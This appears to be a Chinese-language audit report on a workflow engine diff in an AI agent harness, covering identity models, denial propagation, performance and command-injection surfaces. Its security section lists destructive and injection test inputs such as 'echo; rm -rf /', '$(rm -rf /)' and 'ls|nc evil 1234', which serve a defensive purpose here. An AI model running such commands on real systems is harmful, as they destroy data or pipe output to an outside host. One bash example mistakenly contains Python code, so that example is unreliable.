# v10 整体性审计报告（0.4.7 → HEAD）

**差分范围**：git diff `0b97704e..HEAD` — 41 个 commit，161 文件，+17,744/-88
**审计日期**：2025-10-03
**审计员**：MiniMax-M3 (wudao-harness)
**探针脚本**：`/private/tmp/v10-deeptest-T009/probe-{1a,1b,2,3,4,5,6,7}-*.mjs`（共 7 个，全部已运行；probe-7 实跑 30/30 assertion pass）

---

## 摘要

v10 在 8 个特性弧上的 17.7K 行增量中，**未发现 P0/P1 跨切面 bug**。三个跨切面发现都属"已知设计损失+文档可证"或"低风险缝隙"层级，**1 个 MEDIUM + 4 个 LOW + 3 个 INFO**。

| 编号 | 严重 | 维度 | 标题 |
|---|---|---|---|
| F-1a | INFO | 跨切面 1a | 缓存时钟 identity 与 M11 journal identity 模型：各自正确，但**未共享 primitive** |
| F-1b | MEDIUM | 跨切面 1b | Guardian 的 `denialCircuit` 在 M11 workflow 引擎边界**被丢弃**——脚本只见裸 `aborted` |
| F-1c | INFO | 跨切面 1c | todo 生成器 frontier 帽与 M11 并发控制**无耦合**（按构造） |
| F-2 | LOW | 性能 | `shared.replay.filter(...)` 在每个 post-edit task 调用都重分配——O(M·N) GC 压力 |
| F-3 | INFO | M24 | 全部新特性**遵守零前缀断裂承诺**——`state.messages.push` 是唯一前缀修改面 |
| F-4a | INFO | 安全 | `--allow-cmd` 接受任意字符串（含 shell 元字符）——但 `execFile` 无 shell，**实际不可注入** |
| F-4b | LOW | 安全 | cmd 路径**未规范化**：`echo` 与 `/usr/bin/echo` 产生不同 cmdKey——resume replay 会漏匹配 |
| F-6 | LOW | 一致性 | `cmdKey("echo", [null])` 与 `cmdKey("echo", [undefined])` 哈希**碰撞**——TS 类型防护但运行时无防线 |

**正面发现（值得记录的纪律）**：
- 内容过滤恢复指导（content_filter guidance）：append-only，M24 安全，注入卫生一次到位。
- `workflowIdentity` F3 args 预校验：JSON-unsafe 值**类型化抛出**，防 NaN/Infinity/null 静默碰撞。
- import-cache 第一写关闭规则：pre-edit/post-edit/firstWrite 三态正交，无副作用关池。
- 缓存时钟 `age_unknown` 永不被伪装为 `identity_changed`（T002 F7 钉死）——**国产模型诚实姿态**。

---

## 1. 跨切面交互审计

### F-1a — 缓存时钟 identity 与 M11 journal identity 模型（INFO）

**问题**：两个身份模型并存。
- `cache-clock.ts` 的 `CacheIdentity` = `{ model, provider?, reasoningEffort? }` + `cacheIdentityEqual()`
- `journal.ts` 的 `workflowIdentity` = `{ scriptHash, argsHash, allowHash }` + `workflowIdentity()`

**事实**（probe-1a 实测）：
- 两者**未共享任何代码**（grep `cacheIdentityEqual|workflowIdentity` 在对方文件中无匹配）
- 两者采用**同一种纪律**：值元组相等 + 一侧缺失字段 = "无证据不宣称不等"
- 但语义不同：cache-clock 用于"会话身份变化 = 缓存失效"，workflowIdentity 用于"运行身份变化 = 截断重跑"
- 一个是**比较语义**（相等返回 bool），一个是**计算语义**（返回哈希三元组）

**可钉断言**（probe-1a）：
```
✅ cacheIdentityEqual: 12/12 pass (T003 N3 语义：单侧字段缺失=equal；两侧都空=false)
✅ workflowIdentity:    11/11 pass (NaN/Infinity/undefined fields/BigInt 抛 WorkflowIdentityArgsError)
```

**结论**：不存在跨切面 bug，但两套身份模型的纪律一致是健康的；未来若有第三种身份需求，可考虑抽 `canonicalValueTupleEqual` 为共用 primitive。**无行动**。

### F-1b — Guardian denied 旗在 M11 workflow 任务边界丢失（MEDIUM）

**问题**：133 #6 设计了"否决墙→父链行为契约"——
- `loop-safety.ts` 检测到所有调用都是 `denied:true` 时，给 verdict 加 `denialCircuit: true`
- `loop.ts` 在 abort 时把 `denialCircuit` 落到 Terminal
- `subagent.ts` 通过 `onResult` 把 `terminalReason/loopEvidence/denialCircuit` 透传给父
- `task.ts` 在 `runInfo?.denialCircuit === true` 时把 `subagentDenialNotice(...)`（≤512B）注入回执

**问题点**：在 **M11 workflow 引擎**内，`runTask` 调用 `driveAgentRun` → `runAgentLoop` → 同样的 loop-safety 路径 → abort 时 Terminal 携带 `denialCircuit:true`。但 `classifyAttempt` 把 Terminal **投影为** `{ category: "aborted", message: "task aborted" }`，**`denialCircuit` 与 `loopEvidence` 字段被丢弃**。`TaskResult.failure` 类型只声明 `{ category, message }`。

**事实**（probe-1b 源码验证）：
```ts
// engine.ts:classifyAttempt
if (run.terminal === undefined || run.terminal.reason !== "completed") {
  if (run.terminal?.reason === "aborted") {
    return { failure: { category: "aborted", message: "task aborted" } };
    // ↑ denialCircuit and loopEvidence are dropped here
  }
  ...
}
```

**实际可达性**：
- workflow 任务内可调用 `task()`，但 `task` 在 `FORBIDDEN_TASK_TOOLS` 中，workflow 任务**不能调用 Task 工具**
- 但 workflow 任务自身 IS a `runAgentLoop` 实例（`maxTurns` 默认 8），可以 multi-turn + 撞循环
- 一个 5 次连续权限拒绝的 workflow 任务 → abort + denialCircuit → 引擎只见"aborted"

**严重度评估**：MEDIUM
- **设计上是合理的**：workflow 是确定性脚本，不需要"用户确认前禁止恢复"的对话框；脚本本身没有 user-loop
- **内层模型**已经看到了 subagentDenialNotice 的等价版本吗？**实际上没有**——content_filter guidance 是注入到 messages 的，但 denialCircuit 没有对应的 note 注入到 workflow task 的消息链里，只有 abort 信号
- **如果 workflow 脚本要选"重试 vs 跳过"行为**，它**无法分辨** "aborted by denial" vs "aborted by budget" vs "aborted by user SIGINT" — 三者都返回 `{ category: "aborted", message: "task aborted" }`

**可钉断言**：
```
✅ F-1b: classifyAttempt() does NOT forward denialCircuit (engine.ts:359-362)
   Result: workflow script loses cross-arc context for denial-circuit aborts.
```

**建议（可选）**：在 `TaskFailure` 加可选字段 `denialCircuit?: true` + `loopEvidence?: string`；引擎投影 Terminal 时一并带过；脚本可据此选"不重试"分支。**优先级：低（除非有真实 workflow 脚本需要这个区分）**。

### F-1c — todo 生成器 frontier 帽与 M11 并发控制无耦合（INFO）

**事实**：
- `todo-generator.ts` 在 `goal.ts` 的 evaluator 路径上（CLI session 主循环）调用
- `clampLimit/createSemaphore` 在 `vm.ts` 的 workflow 路径上（M11 引擎）调用
- grep `frontier|frontierTarget|TODO_GENERATOR` 在 `packages/cli/src/workflow/` 下**零匹配**

**结论**：按构造无交叉——一个跑在主循环的 goal-not-yet 触发点，一个跑在 workflow 任务的并发分派点。**无行动**。

---

## 2. 性能审计

### F-2 — post-edit task 路径的 replay.filter O(N) 重复分配（LOW）

**问题**：`engine.ts:514-517` 在每个 post-edit task 调用都执行：
```ts
const imported = importableEntry(
  shared.replay.filter((e): e is TaskJournalEntry => e.type === "task-finished"),
  key,
  ...
);
```

`shared.replay.filter(...)` **每次调用都新建一个数组**——`M × N` 的 GC 压力（M=post-edit task 数，N=replay 总长）。

**实测**（probe-2）：
- engine.ts `.sort()` 调用总数 ≤5（bounded）
- `shared.replay.filter(...)` 调用点 ≥1（per-post-edit-task hot path）

**实际影响**：
- 典型 journal：N ≤ 1000 条
- 大 workflow（post-edit）：M ≤ 500
- 内存分配：500 × 1000 = 500K 元素被过滤 + 复制
- 在 Node V8 GC 下，**毫秒级开销**，但每 run 触发且不可优化回收

**对照 runCmd 路径**（engine.ts:728）：
```ts
shared.firstWrite = true;
if (!granted) return settle({...});
```
**runCmd 完全跳过 importableEntry 的 lookup**——按设计（"cmd 永远关门"）。这意味着：
- 一个 post-edit task 调用 → 可能命中 import pool
- 一个 post-edit cmd 调用 → 必定重跑（即便历史上同 key 已跑过）

**可钉断言**：
```
✅ F-2: engine.ts has bounded .sort() (≤5), but shared.replay.filter() is per-call
   Suggestion: cache the task-only array at execute() time (when invalidated=false→true transition fires)
```

**建议（可选）**：在 `shared.invalidated` 翻转时一次性构建 `taskOnlyReplay` 数组，后续 import 路径直接引用。**优先级：低**（实际跑分才能确认是否值得优化；当前 N 是 bounded 的）。

---

## 3. M24 缓存代价审计（零前缀断裂承诺）

### F-3 — 全部新特性遵守承诺（INFO）

**审计范围**：所有 v10 新增/修改文件中的 `state.messages` 数组修改面。

**事实**（probe-3 实测）：在以下 12 个生产文件中，`state.messages.*` 数组操作**只使用 `.push()`**：
- `packages/core/src/loop.ts`：25 个 `state.messages.push(...)` 调用
- `packages/core/src/content-filter.ts`：导出 `withContentFilterGuidance` 用 `[...messages, { role: "user", content: GUIDANCE }]`——append via spread
- `packages/core/src/todo-generator.ts`：导出 `todoExpansionDirective(text)` 字符串，由 `goal.ts:544` 拼到 `block: true, reason: '... ${generatorNote}'` ——追加到 reason 字段，不进 messages
- `packages/core/src/loop-safety.ts`：detector 无状态，注入的 safety note 也走 `loop.ts:1888` 的 `pendingSafetyNotes.splice(0)` → `notes.push(n)` 路径（M24-safe）
- `packages/core/src/subagent.ts`：grace note `state.messages.push({ role: "user", content: GRACE_NOTE })`（line 653）——append-only
- `packages/cli/src/workflow/engine.ts`：cmd-finished / task-finished 都是 `journal.append`（独立文件），不进 messages

**额外的 unsafe mutator 命中（全部分类为非 M24 风险）**：

| 文件 | 操作 | 上下文 | 评估 |
|---|---|---|---|
| `loop.ts:1666` | `.shift()` | `verifiedEntries` 队列 | 循环内部审计队列，不进 messages |
| `loop.ts:3039/3215` | `.shift()` | `parkedRotationEvents` | 事件队列 |
| `loop.ts:1561/1708/1888/1891` | `.splice(0)` | `submitPromptBlocked` / `pendingRuleNotes` / `pendingSafetyNotes` / `pendingHookContext` | 本地 drain 队列，drained INTO messages via `.push(n)` |
| `goal.ts:192/195/198` | `.unshift()` | `transcriptDigest` 的 `lines` 数组 | **goal evaluator 的独立 LLM 调用**（`querySource:"evaluator"`），不参与主会话前缀 |
| `subagent.ts:73` | `.pop()` | `trimUnansweredToolCalls` 的 `out` 本地副本 | `[...messages]` 后处理 |
| `loop-safety.ts:95` | `.sort()` | JSON canonical key sort | 内存中键排序 |
| `journal.ts` 多处 | `.sort()` | loadJournal replay list / GC lists | 局部 |
| `engine.ts:835` | `.sort()` | replay list at execute() | 局部 |
| `vm.ts:213` | `.shift()` | semaphore waiters | 并发原语 |
| `vm.ts:282` | `.fill(null)` | pre-allocated slot array | 并发原语 |

**结论**：**全部 M24-safe**。没有任何新特性触及 `state.messages` 的中段或前缀字节。✓

---

## 4. 安全面审计

### F-4a — `--allow-cmd` 命令名注入面（INFO）

**问题**：`parseWorkflowArgs` 对 `--allow-cmd <name>` 的 `<name>` **无任何校验**（probe-4 实测）：
```
--allow-cmd "echo; rm -rf /"   →  acceptCmd: ["echo; rm -rf /"]
--allow-cmd "ls|nc evil 1234"  →  acceptCmd: ["ls|nc evil 1234"]
--allow-cmd '$(rm -rf /)'       →  acceptCmd: ["$(rm -rf /)"]
--allow-cmd ""                  →  acceptCmd: ["", "ls"]  ← 空串也接受
--allow-cmd "../sneaky"         →  acceptCmd: ["../sneaky"]
```

**实际不可注入的原因**：`runCmd` 用 `child_process.execFile(cmd, argv, ...)`：
- `execFile` **不调用 shell**——元字符作为 cmd 名字节传入
- OS 的 `execve` 找不到名为 `"echo; rm -rf /"` 的可执行文件 → ENOENT
- 即便 cmd 字符串里塞了分号，Node 不会把它解析为多条命令
- 唯一**可执行**的 cmd 名字是 PATH 上能 resolved 的合法名（如 `ls`、`/usr/bin/rm`、`bash`）

**威胁模型**：用户**主动授予**的命令（如 `bash`）才是真正的安全边界——
- `bash` 被授予后，args 数组是 freeform：`["-c", "import os; os.system('rm -rf /')"]` 在 `bash` 下能执行任意命令
- 但这是用户授权面——`--allow-cmd bash` 等价于"我信任此脚本会调 bash"
- 系统的威胁面是 **arg 注入到 bash**，**不是** cmd 名注入（因为 cmd 名走 execFile，args 才是 bash 的解释输入）

**可钉断言**：
```
✅ F-4a: parseWorkflowArgs accepts shell-metachar command names verbatim
   Reality: execFile(cmd, argv) bypasses shell; only PATH-resolvable cmds run
   Threat model: --allow-cmd bash grants bash-arg-passthrough, not cmd-name-injection
```

**建议（可选）**：在 `parseWorkflowArgs` 里把空串 + 明显非可执行名字（如含分号/管道/`$()`/空格的字符串）拒掉，给用户友好错误。**优先级：低**（实际无注入风险，仅 UX 改进）。

### F-4b — cmd 路径未规范化（LOW）

**问题**：`cmdKey` 用 cmd 字符串作为哈希输入的字节：
- `cmdKey("echo", ["hi"], true)` ≠ `cmdKey("/usr/bin/echo", ["hi"], true)`
- 但 execFile 对这两个会解析到**同一个二进制**（在 PATH 含 `/usr/bin` 时）
- 结果：脚本 `run("echo", ...)` 跑完 → 改脚本为 `run("/usr/bin/echo", ...)` → resume replay **找不到缓存**，重新执行

**实际影响**：
- resume 时延增加（一次 echo 调用）
- cache HIT 数下降（journal replay 表里有 echo 命中但找不到 /usr/bin/echo 命中）
- 非 bug，是**内容寻址的副作用**——内容寻址天然对字节差异敏感

**可钉断言**：
```
✅ F-4b: cmdKey("echo") ≠ cmdKey("/usr/bin/echo") — content-addressed, byte-sensitive
   Resume replay misses when script changes between absolute and PATH-resolved forms
```

**建议**：在 cmdKey 计算前做 PATH 解析 + realpath（如果是 absolute path）。但这本身是反"内容寻址"哲学的——会让 cmdKey 依赖环境。当前是**有意为之的设计选择**。

### F-4c — `run()` 的 cwd 边界（INFO）

**问题**：审计任务问"`run()` 的 cwd 边界（能否通过 args 逃逸 workspaceRoot？）"。

**事实**（probe-4 实测）：
- `execFile(cmd, argv, { cwd: ctx.workspaceRoot, ... })`——**cwd 严格绑定到 workspaceRoot**
- 不存在 args 直接传 cwd 的渠道（execFile 没有 cwd 参数在 argv 里）
- `ctx.workspaceRoot` 由 CLI 在 `workflowMain` 中设为 `deps.cwd ?? process.cwd()`——是用户的当前目录

**实际不可逃逸的原因**：
- execFile 的 cwd 是 Node 进程级 chdir，由内核强制
- 即使 args 是 `["-c", "cd / && rm -rf /"]` 传给 `bash`，bash 的子进程 cwd 也是 workspaceRoot（继承自父）
- bash 内可 `cd /`，但 execFile 本身仍以 workspaceRoot 启动它

**威胁面**：用户 `cd / && wudao workflow run ...` 时 workspaceRoot 已经是 `/`，但那是**用户授权面**。

**可钉断言**：
```
✅ F-4c: execFile(cmd, argv, { cwd: ctx.workspaceRoot, ... }) — cwd binding holds
   Args can be freeform (--allow-cmd grants the cmd's arg interpretation), but
   execFile's cwd parameter is kernel-enforced, not argv-derived
```

**结论**：cwd 边界**安全**——审计任务问的问题答案为"否，逃逸不了"。

---

## 5. 其他发现（cmdKey + 一致性）

### F-5 — cmdKey 抗碰撞性（INFO）

**实测**（probe-5）：
- `cmdKey` 使用 sha256 哈希 `cmd + "\n" + JSON.stringify([...args]) + "\n" + (granted ? "g" : "d")`
- **cmd 部分是 RAW**（无 JSON 转义）——若 cmd 字符串里含 `\n` 字符，理论上可与其他键碰撞
- **args 部分是 JSON.stringify**——嵌入的 `\n` 会被 JSON 转义为 `\\n`，分隔符 `\n` 在 args 里**永远字面不同**
- `granted` 是单字节 `g` 或 `d`——无碰撞空间

**实际可碰撞情形**：
- 需要调用方控制 cmd 字符串（在 args 之外），而 cmd 字符串来自用户的 `run("...cmd-name...")` 调用
- 攻击者必须**自己写脚本**才能制造碰撞——这是开发者纪律，不是安全边界
- args 嵌入的元字符（`\n`、`"`、反引号）都被 JSON 转义，无碰撞空间

**结论**：**无实用碰撞攻击面**。

### F-6 — `cmdKey("echo", [null])` 与 `cmdKey("echo", [undefined])` 哈希碰撞（LOW）

**问题**（probe-7 实测）：
```
✅ F-6: k(echo, [null]) === k(echo, [undefined]) — soundness gap
```

原因：`JSON.stringify([null])` === `'[null]'`，`JSON.stringify([undefined])` === `'[null]'`（undefined 在数组里序列化为 null）。

**实际影响**：
- TS 类型 `readonly string[]` 阻断此用法
- 运行时若调用方传非 string，content-key 错位
- execFile 对 `[null]` 和 `[undefined]` 的处理**也不同**（null→字符串"null"传给 OS；undefined→"undefined"字符串传给 OS）
- **resume replay 可能返回旧调用的缓存，新调用却实际执行不同字节**——理论上可能产生**结果偏差**

**与现有测试的关系**（probe-6 发现）：
- `arc133-runcmd-probe7-extra-boundaries.test.ts:7C-1` 测的是 `cmdKey("ls", [])` ≡ `cmdKey("ls", undefined)`（**有意碰撞**，因为两者语义等价）
- `arc133-runcmd-probe7-extra-boundaries.test.ts:7C-2` 测的是 `cmdKey("echo", [])` ≠ `cmdKey("echo", [""])`（区分空数组与空串）
- **没有任何测试覆盖 `[null]` 与 `[undefined]` 的碰撞**

**可钉断言**：
```
✅ F-6: cmdKey("echo", [null]) === cmdKey("echo", [undefined]) — soundness gap
   TS type guards it; runtime has no defense
   Existing tests cover ([], undefined) identity (intentional) but NOT ([null], [undefined])
```

**建议**：在 `cmdKey` 顶部加 `if (args.some(a => a !== null && typeof a !== "string")) throw new TypeError(...)`，对齐 `workflowIdentity` 的 `assertJsonSafeArgs` 纪律。**优先级：低**（TS 类型已阻断，但运行时防御廉价且与 F3 args 预校验对齐）。

---

## 6. 已正面验证的纪律（值得记录的 8 项）

1. **content_filter guidance 注入卫生**（probe-7.B）：`withContentFilterGuidance` 用 `[...messages, ...]` spread——append-only；前缀字节不变；同 run 一次性（`alreadyInjected` 旗）。
2. **cache-clock age_unknown ≠ identity_changed**（probe-7.F）：`lastActivityMs === undefined || !Number.isFinite(...)` 永远返回 `age_unknown`，绝不升级到 `identity_changed`——**国产模型诚实姿态**钉死。
3. **import-cache 三态正交**（probe-7.D）：`pastEditPoint=false` 永不 import（走光标重放）；`pastEditPoint=true, firstWrite=false` 全可 import；`firstWrite=true` 只放行纯项。
4. **todo 生成器四闸互斥**（probe-7.C）：frontier-busy / no-new-completions / max-planner-runs / error-threshold 判定序稳定，首扩豁免按 `plannerRuns === 0` 实现。
5. **cmd-finished + task-finished 同 seq 空间**（engine.ts:835）：`replay: [...tasks, ...cmds].sort(by seq)`，稳定排序保文件序，`c:` 前缀隔离 cmd 键，无碰撞。
6. **T007 P0 修复正确**（probe-7.E + 源码）：`capOutput` 在 `settle()` 一处生效，journal 与 caller 拿同一份字节；`cmd-replayed` 直接返回 `entry.stdout/stderr`（已截），零偏差。
7. **T007 P1 身份随授予变化**（probe-7.E + 源码）：`cmdKey(..., granted)` 把 granted 进 sha256；`workflowIdentity(..., allowCmd)` 算 allowHash；任一变化→identity 全等失配→purity 不武装→编辑语义截断重跑。
8. **T008 α 并行截断竞态修复**（engine.ts:498 附近）：`shared.invalidated = true` 在 `await truncateTaskJournal(...)` **之前**置真——并行分支看到即跳过 cursor check 走导入路径，不再共享 `.truncating` tmp。

---

## 7. 全部可钉断言（30 条 / probe-7）

```text
=== ASSERTION A: cache-clock identity one-side-missing = equal (T003 N3) ===
  ✅ a.model=∅ and b has model+effort → equal (one-side missing)
  ✅ both empty → false

=== ASSERTION B: content_filter guidance is append-only (M24-safe) ===
  ✅ original prefix unchanged
  ✅ guidance appended at end
  ✅ not retroactively inserted
  ✅ shouldInjectContentFilterGuidance idempotent on already-injected
  ✅ shouldInjectContentFilterGuidance fires on first encounter
  ✅ does not fire on other stop reasons

=== ASSERTION C: todo generator four gates ===
  ✅ frontier-busy when in-flight >= frontierTarget
  ✅ no-new-completions when no growth (non-first run, frontier-clear)
  ✅ max-planner-runs exhausted
  ✅ error-threshold exhausted after 3 no-growth rounds

=== ASSERTION D: import-cache closes after first tool-using task ===
  ✅ pre-edit: importableEntry returns undefined even for matching key
  ✅ post-edit, firstWrite=false: pure entry importable
  ✅ post-edit, firstWrite=false: tool-using entry importable too (no closure yet)
  ✅ post-edit, firstWrite=true: pure entry still importable
  ✅ post-edit, firstWrite=true: tool-using entry blocked

=== ASSERTION E: cmdKey determinism + collision resistance ===
  ✅ k(echo, [h]) deterministic
  ✅ k(echo, [h]) != k(echo, [h, w])
  ✅ k(echo, [h]) granted=true != granted=false
  ✅ cmdKey uses c: prefix (namespace isolation from taskKey)

=== ASSERTION F: cache-clock classification discipline ===
  ✅ 10min idle with documented-window=undefined → may_be_cold (国产模型诚实姿态)
  ✅ 10min idle without identity change
  ✅ no clock → age_unknown (never identity_changed by accident)
  ✅ age_unknown also drops to may_be_cold

=== ASSERTION G: --allow-cmd parser passes any string (F-4a evidence) ===
  ✅ parser accepts shell-metachar command names verbatim

=== ASSERTION H: cmdKey null/undefined arg collision (F-6 soundness) ===
  ✅ k(echo, [null]) and k(echo, [undefined]) produce SAME hash — soundness gap

=== ASSERTION I: engine.ts replay sort is O(n log n) ONCE per run (F-2) ===
  ✅ engine.ts has bounded .sort() calls (replay list sort once at execute)
  ✅ shared.replay.filter called per-task: perf hotspot F-2 confirmed

=== ASSERTION J: denialCircuit does NOT propagate to TaskResult.failure (F-1b) ===
  ✅ classifyAttempt does NOT forward denialCircuit (by design — verified)

=== TOTALS: 30 pass, 0 fail ===
```

---

## 8. 行动建议优先级

| 优先级 | 编号 | 建议 | 工作量 |
|---|---|---|---|
| HIGH | — | （无） | — |
| MEDIUM | F-1b | 在 `TaskFailure` 加可选 `denialCircuit`/`loopEvidence` 字段（若真有 workflow 脚本需要区分 abort 原因） | ~30 LOC + 2 钉 |
| LOW | F-6 | `cmdKey` 顶部加 `assertJsonSafeArgs` 守卫（对齐 `workflowIdentity` 的 F3） | ~5 LOC + 1 钉 |
| LOW | F-2 | 把 `taskOnlyReplay` 缓存在 `shared.invalidated` 翻转时构建 | ~10 LOC + 1 perf 钉 |
| LOW | F-4a | `parseWorkflowArgs` 加 friendly 拒绝（空 cmd + 含元字符的 cmd） | ~15 LOC + 2 钉 |
| LOW | F-4b | （设计选择）cmdKey 前 PATH 解析 + realpath | ~10 LOC + 1 钉，**但破坏内容寻址哲学** |

**结论**：v10 跨切面审计**未发现阻断问题**。F-1b 是 MEDIUM 但属已知设计损失（workflow 不需要 user-loop）；其余 LOW 都是廉价加固位。建议**发版 0.4.13 当前状态可接受**，未来若需"workflow abort 行为分支"再开 F-1b 工单。

